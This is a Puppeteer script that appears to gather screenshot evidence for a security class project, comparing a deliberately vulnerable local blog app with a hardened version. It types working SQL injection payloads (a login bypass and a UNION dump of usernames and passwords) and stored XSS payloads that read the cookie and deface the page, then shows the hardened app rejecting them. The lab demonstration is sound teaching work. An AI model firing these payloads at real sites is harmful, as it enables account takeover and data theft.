// Screenshot evidence collector for the MiniBlog security project.
// Run the vulnerable app on :5001 and the hardened app on :5002 first.
import puppeteer from 'puppeteer-core';
import fs from 'fs';
import { execSync } from 'child_process';

const V = 'http://127.0.0.1:5001';
const S = 'http://127.0.0.1:5002';
const OUT = '/downloads/security-project/screenshots/';
const EV = '/downloads/security-project/evidence/';
const manifest = [];
const dialogs = [];
const executed = {};

const PAYLOAD_SQLI_BYPASS = "' OR 1=1 --";
const PAYLOAD_SQLI_UNION = "' UNION SELECT 1, group_concat(username || ':' || password), 3 FROM users --";
const PAYLOAD_SQLI_FAIL = "admin' AND '1'='2";
const PAYLOAD_XSS_ALERT = "<script>alert('Cookies: ' + document.cookie)</script>";
const PAYLOAD_XSS_DEFACE =
  "<script>document.body.insertAdjacentHTML('afterbegin','<div style=\"background:#c0392b;color:#fff;padding:18px;text-align:center;font:800 19px sans-serif;direction:ltr\">XSS executed — this page was modified by a comment<br><span style=\"font:400 14px monospace\">stolen cookie: '+document.cookie+'</span></div>')</script>";

const browser = await puppeteer.launch({
  executablePath: '/usr/bin/google-chrome',
  headless: 'new',
  args: ['--no-sandbox', '--disable-dev-shm-usage', '--font-render-hinting=none'],
});

async function newPage() {
  const ctx = await browser.createBrowserContext();
  const page = await ctx.newPage();
  await page.setViewport({ width: 1280, height: 800, deviceScaleFactor: 1 });
  page.on('dialog', async (d) => {
    dialogs.push({ url: page.url(), type: d.type(), message: d.message() });
    await d.dismiss();
  });
  return page;
}

async function shot(page, name, label, fullPage = false) {
  await page.screenshot({ path: OUT + name, fullPage });
  manifest.push({ file: name, label, url: page.url(), taken_at: new Date().toISOString() });
  console.log('shot', name, '<-', page.url());
}

async function submit(page, selector = 'button[type=submit]') {
  await Promise.all([page.waitForNavigation({ waitUntil: 'networkidle0' }), page.click(selector)]);
}

async function vulnLogin(page, user, pass) {
  await page.goto(V + '/login', { waitUntil: 'networkidle0' });
  await page.type('#username', user);
  await page.type('#password', pass);
  await submit(page);
}

// ---------- 1. Vulnerable app: login page ----------
let p = await newPage();
await p.goto(V + '/login', { waitUntil: 'networkidle0' });
await shot(p, '01_vuln_login.png', 'Vulnerable login page');

// ---------- 2. SQL injection: login bypass ----------
await p.type('#username', PAYLOAD_SQLI_BYPASS);
await p.type('#password', 'anything');
await shot(p, '02_sqli_bypass_payload.png', 'SQLi payload typed into the login form');
await submit(p);
await shot(p, '03_sqli_bypass_result.png', 'Logged in as admin without knowing the password');

// ---------- 3. SQL injection: UNION data dump ----------
let p2 = await newPage();
await p2.goto(V + '/login', { waitUntil: 'networkidle0' });
await p2.type('#username', PAYLOAD_SQLI_UNION);
await p2.type('#password', 'anything');
await shot(p2, '04_sqli_union_payload.png', 'UNION-based payload typed into the login form');
await submit(p2);
await shot(p2, '05_sqli_union_dump.png', 'users table (usernames + plaintext passwords) dumped through the login form');

// ---------- 4. The raw SQL that string concatenation builds ----------
let p3 = await newPage();
await p3.goto(V + '/login', { waitUntil: 'networkidle0' });
await p3.type('#username', PAYLOAD_SQLI_FAIL);
await p3.type('#password', 'wrongpass');
await submit(p3);
executed['failed_login'] = await p3.$eval('.debug', (el) => el.innerText.replace(/^DEBUG[^\n]*\n/, '').trim());
await shot(p3, '06_sqli_query_built.png', 'Failed attempt showing the raw SQL built by string concatenation');

// ---------- 5. Stored XSS: alert fires on page load (evidence from the real dialog) ----------
let p4 = await newPage();
await vulnLogin(p4, PAYLOAD_SQLI_BYPASS, 'anything');   // same context, so a remember_me cookie exists
await p4.type('#body', PAYLOAD_XSS_ALERT);
await submit(p4);
await new Promise((r) => setTimeout(r, 800));
fs.writeFileSync(EV + 'xss_alert_dialog.json', JSON.stringify(dialogs, null, 2));
console.log('dialogs', JSON.stringify(dialogs));

execSync(`python3 - <<'PY'
import sqlite3
con = sqlite3.connect('/downloads/security-project/app/vuln.db')
con.execute("DELETE FROM comments WHERE body LIKE '%alert(%'")
con.commit(); con.close()
print('cleaned alert comment')
PY`);

// ---------- 6. Stored XSS: page defacement + cookie theft ----------
let p5 = await newPage();
await vulnLogin(p5, PAYLOAD_SQLI_BYPASS, 'anything');
await p5.type('#body', PAYLOAD_XSS_DEFACE);
await p5.$eval('#body', (el) => { el.scrollTop = 0; });
await shot(p5, '07_xss_payload_typed.png', 'XSS payload typed into the comment box', true);
await submit(p5);
await p5.reload({ waitUntil: 'networkidle0' });
await new Promise((r) => setTimeout(r, 600));
await shot(p5, '08_xss_executed.png', 'Stored XSS runs on page load: page defaced and the remember_me cookie read by script', true);
executed['xss_dom'] = await p5.evaluate(() => document.cookie);

// ---------- 7. Hardened app ----------
let q = await newPage();
await q.goto(S + '/login', { waitUntil: 'networkidle0' });
await shot(q, '09_secure_login.png', 'Hardened login page');

await q.type('#username', PAYLOAD_SQLI_BYPASS);
await q.type('#password', 'anything');
await shot(q, '10_secure_sqli_attempt.png', 'Same SQLi payload typed into the hardened login form');
await submit(q);
await shot(q, '11_secure_sqli_failed.png', 'Same payload rejected: the parameterized query treats it as a plain string');

// second attempt with the UNION payload, then the audit log
await q.goto(S + '/login', { waitUntil: 'networkidle0' });
await q.type('#username', PAYLOAD_SQLI_UNION);
await q.type('#password', 'anything');
await submit(q);
// correct credentials still work (the fix must not lock the real user out)
await q.goto(S + '/login', { waitUntil: 'networkidle0' });
await q.type('#username', 'admin');
await q.type('#password', 'P@ssw0rd123');
await submit(q);
await shot(q, '14_secure_login_success.png', 'Correct password accepted on the hardened app: PBKDF2 hash verification works');

await q.goto(S + '/audit', { waitUntil: 'networkidle0' });
await shot(q, '12_secure_audit_log.png', 'Audit log: injection attempts recorded as failed, legit login recorded as success');

// ---------- 8. Stored XSS on the hardened app ----------
await q.goto(S + '/', { waitUntil: 'networkidle0' });
await q.type('#body', PAYLOAD_XSS_DEFACE);
await submit(q);
await q.reload({ waitUntil: 'networkidle0' });
await q.evaluate(() => window.scrollTo(0, 0));
await shot(q, '13_secure_xss_escaped.png', 'Same XSS payload rendered as harmless text: no script runs, page intact');

const cookies = await q.cookies();
fs.writeFileSync(
  EV + 'secure_cookies.json',
  JSON.stringify(cookies.map((c) => ({ name: c.name, httpOnly: c.httpOnly, sameSite: c.sameSite })), null, 2)
);
fs.writeFileSync(EV + 'executed_sql.json', JSON.stringify(executed, null, 2));
fs.writeFileSync(EV + 'screenshots_manifest.json', JSON.stringify(manifest, null, 2));
console.log('done', manifest.length, 'screenshots');
await browser.close();
